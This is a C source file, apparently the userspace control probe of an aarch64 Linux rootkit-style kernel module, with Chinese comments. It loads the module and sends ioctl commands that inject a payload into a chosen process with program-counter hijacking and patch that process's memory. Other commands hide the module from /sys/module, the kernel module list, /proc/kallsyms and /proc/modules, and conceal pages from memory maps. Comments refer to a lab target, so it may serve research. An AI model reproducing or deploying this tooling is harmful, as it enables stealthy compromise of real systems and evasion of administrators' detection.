/*
 * memd - 常驻探针（纯 syscall，无 libc，静态 aarch64）
 *
 * 为什么需要常驻：模块是单例，finit_module 每次都会占位；探针一退出，
 * anon fd 随进程销毁，下一个探针再 finit_module 就是 -EEXIST。
 * 所以必须一次加载、多轮命令。
 *
 * 命令（从 stdin 读一行，空格分隔）：
 *   t <pid>     投递 payload 到 pid（含 pc 劫持）
 *   r           读回上一轮 payload 的结果并登记隐藏页
 *   s           打印状态
 *   x <0|1>     隐藏 / 重建 /sys/module/<name>
 *   u <0|1>     摘链 / 回链 modules 链表（摘链连带清 /proc/kallsyms）
 *   o <0|1>     装 / 卸 /proc/modules 行过滤（本体 + .cfi_jt 各一条）
 *   p           读 /proc/modules 过滤命中数（hidden|entered<<16|jt<<23）
 *   l           读已登记隐藏页组数（low8=cnt high8=dropped）
 *   c <pid> <addr_hex> <len> <hexbytes>
 *               登记补丁并立即写入（ioctl 21）
 *   v           写回全部原字节（ioctl 22）
 *   w           读补丁表状态（ioctl 23，cnt<<24|applied<<16|hits）
 *   i           读 icache 刷成功次数（ioctl 24）
 *   a <path>    touch 一个文件（给 lab 靶标发“跑一次”信号）
 *   e <sec>     批处理里的秒级等待
 *   z           一键恢复全部痕迹开关（卸载前必须先走这条）
 *   q           退出（模块留在内核里）
 */
typedef unsigned long u64;

#define SYS_openat     56
#define SYS_close      57
#define SYS_write      64
#define SYS_read       63
#define SYS_readlinkat 78
#define SYS_ioctl      29
#define SYS_finit_module 273
#define SYS_getpid     172
#define SYS_nanosleep  101
#define AT_FDCWD       (-100)
#define O_WRONLY       1
#define O_CREAT        0100	/* arm64：八进制 0100 = 0x40 */

static long sc4(long n, long a, long b, long c, long d)
{
	register long x0 asm("x0") = a;
	register long x1 asm("x1") = b;
	register long x2 asm("x2") = c;
	register long x3 asm("x3") = d;
	register long x8 asm("x8") = n;

	asm volatile("svc #0" : "+r"(x0)
		     : "r"(x1), "r"(x2), "r"(x3), "r"(x8) : "memory");
	return x0;
}

static long sys_write(int fd, const void *b, u64 n) { return sc4(SYS_write, fd, (long)b, n, 0); }
static long sys_read(int fd, void *b, u64 n) { return sc4(SYS_read, fd, (long)b, n, 0); }
static long sys_openat(int at, const char *p, long f) { return sc4(SYS_openat, at, (long)p, f, 0); }
static long sys_readlinkat(int at, const char *p, char *b, u64 n) { return sc4(SYS_readlinkat, at, (long)p, (long)b, n); }
static long sys_ioctl(int fd, unsigned long c, unsigned long a) { return sc4(SYS_ioctl, fd, (long)c, (long)a, 0); }
static long sys_finit(int fd, const char *p, int f) { return sc4(SYS_finit_module, fd, (long)p, f, 0); }
static long sys_getpid(void) { return sc4(SYS_getpid, 0, 0, 0, 0); }
static long sys_sleep(long sec) { long t[2]; t[0] = sec; t[1] = 0; return sc4(SYS_nanosleep, (long)t, 0, 0, 0); }

static u64 slen(const char *s) { u64 n = 0; while (s[n]) n++; return n; }
static void puts_(const char *s) { sys_write(1, s, slen(s)); }

static void puthex(u64 v)
{
	char b[19];
	int i = 18;

	b[18] = 0;
	if (!v) { puts_("0"); return; }
	while (v && i > 0) {
		int d = v & 0xf;

		b[--i] = d < 10 ? '0' + d : 'a' + d - 10;
		v >>= 4;
	}
	puts_(&b[i]);
}

static void putdec(long v)
{
	char b[24];
	int i = 23;

	b[23] = 0;
	if (v == 0) { puts_("0"); return; }
	if (v < 0) { puts_("-"); v = -v; }
	while (v && i > 0) { b[--i] = '0' + (v % 10); v /= 10; }
	puts_(&b[i]);
}

static long atoi_(const char *s)
{
	long v = 0;

	while (*s >= '0' && *s <= '9')
		v = v * 10 + (*s++ - '0');
	return v;
}

static long hexval_(char c)
{
	if (c >= '0' && c <= '9') return c - '0';
	if (c >= 'a' && c <= 'f') return c - 'a' + 10;
	if (c >= 'A' && c <= 'F') return c - 'A' + 10;
	return -1;
}

static long strhex_(const char *s)
{
	long v = 0;
	long d;

	while ((d = hexval_(*s)) >= 0) { v = (v << 4) | d; s++; }
	return v;
}

/* 把 hex 字符串按字节写进 buf（内存字节序，两个字符一个字节）；返回写入字节数 */
static int hexbytes_(const char *s, unsigned char *buf, int cap)
{
	int n = 0;

	while (n < cap) {
		long hi = hexval_(s[0]);
		long lo;

		if (hi < 0) break;
		lo = hexval_(s[1]);
		if (lo < 0) break;
		buf[n++] = (unsigned char)((hi << 4) | lo);
		s += 2;
	}
	return n;
}

/* 跳过空白 */
static const char *skipws_(const char *s)
{
	while (*s == ' ' || *s == '\t')
		s++;
	return s;
}


/*
 * 找自己的那个匿名 fd：**不看 anon inode 的名字**。
 * tag 一换（比如换成系统里本来就有一堆的 dmabuf），按名字匹配就会撞到别人的 fd；
 * 而且那名字只写在 readlink 里，随时可变。改用 ioctl PING 的返回值判定：
 * 先把 readlink 以 "anon_inode:" 开头的筛出来，再逐个验，不对每个 fd 乱 ioctl。
 */
static int find_anon_fd(void)
{
	char path[32];
	char buf[128];
	int fd;

	for (fd = 3; fd < 256; fd++) {
		int n = 0;
		long v = fd, r;

		path[0]='/';path[1]='p';path[2]='r';path[3]='o';
		path[4]='c';path[5]='/';path[6]='s';path[7]='e';
		path[8]='l';path[9]='f';path[10]='/';path[11]='f';
		path[12]='d';path[13]='/';
		n = 14;
		if (v >= 100) { path[n++] = '0' + (v/100); v %= 100; }
		if (n > 14 || v >= 10) { path[n++] = '0' + (v/10); v %= 10; }
		path[n++] = '0' + v;
		path[n] = 0;

		r = sys_readlinkat(AT_FDCWD, path, buf, sizeof(buf) - 1);
		if (r <= 0) continue;
		buf[r] = 0;
		if (buf[0] != 'a' || buf[1] != 'n') continue;   /* anon_inode:... */
		if (sys_ioctl(fd, 0x4600UL, 0) == 0x4b4d4f44L)
			return fd;
	}
	return -1;
}

/* 从 stdin 读一行（阻塞）；返回长度，0=EOF */
static int readline(char *buf, int cap)
{
	int n = 0;

	while (n < cap - 1) {
		char c;
		long r = sys_read(0, &c, 1);

		if (r <= 0) break;
		if (c == '\n') break;
		buf[n++] = c;
	}
	buf[n] = 0;
	return n;
}

static void status(int mfd)
{
	long rc;

	puts_("[st] anon_fd=");
	putdec(mfd);
	rc = sys_ioctl(mfd, 0x4602UL, 0);
	puts_(" status=");
	putdec(rc);
	puts_(" (low8=unlinked high8=delivered_fd)\n");
}

int cmain(long *sp)
{
	long argc = sp[0];
	char **argv = (char **)&sp[1];
	const char *ko;
	char cmd[64];
	int kfd, mfd;
	long rc;

	puts_("[memd] pid=");
	putdec(sys_getpid());
	puts_("\n");

	if (argc < 2) {
		puts_("[memd] usage: memd <module.ko>\n");
		return 1;
	}
	ko = argv[1];

	kfd = (int)sys_openat(AT_FDCWD, ko, 0);
	if (kfd < 0) {
		puts_("[memd] open ko failed "); putdec(kfd); puts_("\n");
		return 2;
	}
	rc = sys_finit(kfd, "", 0);
	puts_("[memd] finit_module rc="); putdec(rc); puts_("\n");
	if (rc != 0 && rc != -17)   /* -17 = 已加载，可以继续用已有 fd */
		return 3;

	mfd = find_anon_fd();
	puts_("[memd] anon fd="); putdec(mfd); puts_("\n");
	if (mfd < 0) {
		puts_("[memd] anon fd not found\n");
		return 4;
	}

	rc = sys_ioctl(mfd, 0x4600UL, 0);
	puts_("[memd] ping rc="); puthex((u64)rc); puts_("\n");

	/* 默认就装上 maps 过滤 kprobe */
	rc = sys_ioctl(mfd, 0x4607UL, 0);
	puts_("[memd] armhide rc="); putdec(rc); puts_("\n");

	puts_("[memd] ready. cmds: t <pid> | r | s | q\n");

	for (;;) {
		int n = readline(cmd, sizeof(cmd));

		if (n <= 0) {
			puts_("[memd] eof, exit\n");
			break;
		}
		if (cmd[0] == 'q') {
			puts_("[memd] quit\n");
			break;
		}
		if (cmd[0] == 'h') {
			rc = sys_ioctl(mfd, 0x4609UL, 0);   /* HIDESTAT */
			puts_("[memd] hidestat="); puthex((u64)rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'e') {
			/* e <sec> ：批处理里的秒级等待（与目标轮询周期对齐） */
			long s = atoi_(&cmd[1]);

			if (s <= 0) s = 1;
			while (s-- > 0) sys_sleep(1);	/* sys_sleep 的单位是**秒** */
			continue;
		}
		if (cmd[0] == 'a') {
			/* a <path> ：touch 一个文件（给 lab 靶标做“跑一次”信号） */
			const char *p = skipws_(&cmd[1]);
			long fd = sys_openat(AT_FDCWD, p, O_WRONLY | O_CREAT);

			puts_("[memd] touch "); puts_(p);
			if (fd >= 0) { sc4(SYS_close, fd, 0, 0, 0); puts_(" rc=0\n"); }
			else { puts_(" rc="); putdec(fd); puts_("\n"); }
			continue;
		}
		if (cmd[0] == 'g') {
			rc = sys_ioctl(mfd, 0x460aUL, 0);   /* REFHITS */
			puts_("[memd] refhits="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'b') {
			rc = sys_ioctl(mfd, 0x460bUL, 0);   /* BADSTAT */
			puts_("[memd] badstat="); puthex((u64)rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'k') {
			rc = sys_ioctl(mfd, 0x460cUL, 0);   /* KSYMARM */
			puts_("[memd] ksymarm rc="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'm') {
			rc = sys_ioctl(mfd, 0x460dUL, 0);   /* KSYMHITS */
			puts_("[memd] ksymhits="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'x') {
			long on = atoi_(&cmd[2]);

			rc = sys_ioctl(mfd, 0x460fUL, (unsigned long)on);  /* SYSFS */
			puts_("[memd] sysfs hide on="); putdec(on);
			puts_(" rc="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'u') {
			long on = atoi_(&cmd[2]);

			rc = sys_ioctl(mfd, 0x4601UL, (unsigned long)on);  /* HIDE 摘链/回链 */
			puts_("[memd] unlink on="); putdec(on);
			puts_(" rc="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'o') {
			long on = atoi_(&cmd[2]);

			rc = sys_ioctl(mfd, on ? 0x4610UL : 0x4612UL, 0);  /* MODHIDE / MODHOFF */
			puts_("[memd] modhide on="); putdec(on);
			puts_(" rc="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'p') {
			rc = sys_ioctl(mfd, 0x4611UL, 0);                  /* MODHITS */
			puts_("[memd] modhits="); puthex((u64)rc);
			puts_(" (hidden|entered<<16|jt<<23)\n");
			continue;
		}
		if (cmd[0] == 'z') {
			rc = sys_ioctl(mfd, 0x4614UL, 0);                  /* UNSTEALTH */
			puts_("[memd] unstealth rc="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'l') {
			rc = sys_ioctl(mfd, 0x4613UL, 0);                  /* HIDEPGS */
			puts_("[memd] hidepgs="); puthex((u64)rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 's') {
			status(mfd);
			continue;
		}
		if (cmd[0] == 'r') {
			rc = sys_ioctl(mfd, 0x4603UL, 0);   /* QUEUE arg=0 → 只读结果 */
			puts_("[memd] read_result rc="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'c') {
			/* c <pid> <addr_hex> <len> <hexbytes> ：PATCHSET（ioctl 21） */
			struct { unsigned int pid, len; unsigned long addr, buf; } req;
			const char *p = skipws_(&cmd[1]);
			long pid = atoi_(p);
			long len;
			int nb;
			static unsigned char bytes[32];

			while (*p >= '0' && *p <= '9') p++;
			p = skipws_(p);
			req.addr = (unsigned long)strhex_(p);
			while (hexval_(*p) >= 0) p++;
			p = skipws_(p);
			len = atoi_(p);
			while (*p >= '0' && *p <= '9') p++;
			p = skipws_(p);
			nb = hexbytes_(p, bytes, (int)sizeof(bytes));
			if (len <= 0) len = nb;
			req.pid = (unsigned int)pid;
			req.len = (unsigned int)len;
			req.buf = (unsigned long)bytes;
			puts_("[memd] patchset pid="); putdec(pid);
			puts_(" addr="); puthex((u64)req.addr);
			puts_(" len="); putdec(len);
			puts_(" bytes="); putdec(nb);
			rc = sys_ioctl(mfd, 0x4615UL, (unsigned long)&req);
			puts_(" rc="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'v') {
			rc = sys_ioctl(mfd, 0x4616UL, 0);   /* PATCHRESTORE（ioctl 22） */
			puts_("[memd] patchrestore rc="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 'w') {
			rc = sys_ioctl(mfd, 0x4617UL, 0);   /* PATCHSTAT（ioctl 23） */
			puts_("[memd] patchstat="); puthex((u64)rc);
			puts_(" (cnt<<24|applied<<16|hits)\n");
			continue;
		}
		if (cmd[0] == 'i') {
			rc = sys_ioctl(mfd, 0x4618UL, 0);   /* ICACHEHITS（ioctl 24） */
			puts_("[memd] icache_hits="); putdec(rc); puts_("\n");
			continue;
		}
		if (cmd[0] == 't') {
			long pid = atoi_(&cmd[2]);

			if (pid <= 0) { puts_("[memd] need pid\n"); continue; }
			rc = sys_ioctl(mfd, 0x4603UL, (unsigned long)pid);
			puts_("[memd] queue pid="); putdec(pid);
			puts_(" rc="); putdec(rc); puts_("\n");
			rc = sys_ioctl(mfd, 0x4600UL, 0);   /* 触发 kprobe */
			puts_("[memd] trigger rc="); puthex((u64)rc); puts_("\n");
			continue;
		}
		puts_("[memd] unknown cmd\n");
	}

	return 0;
}
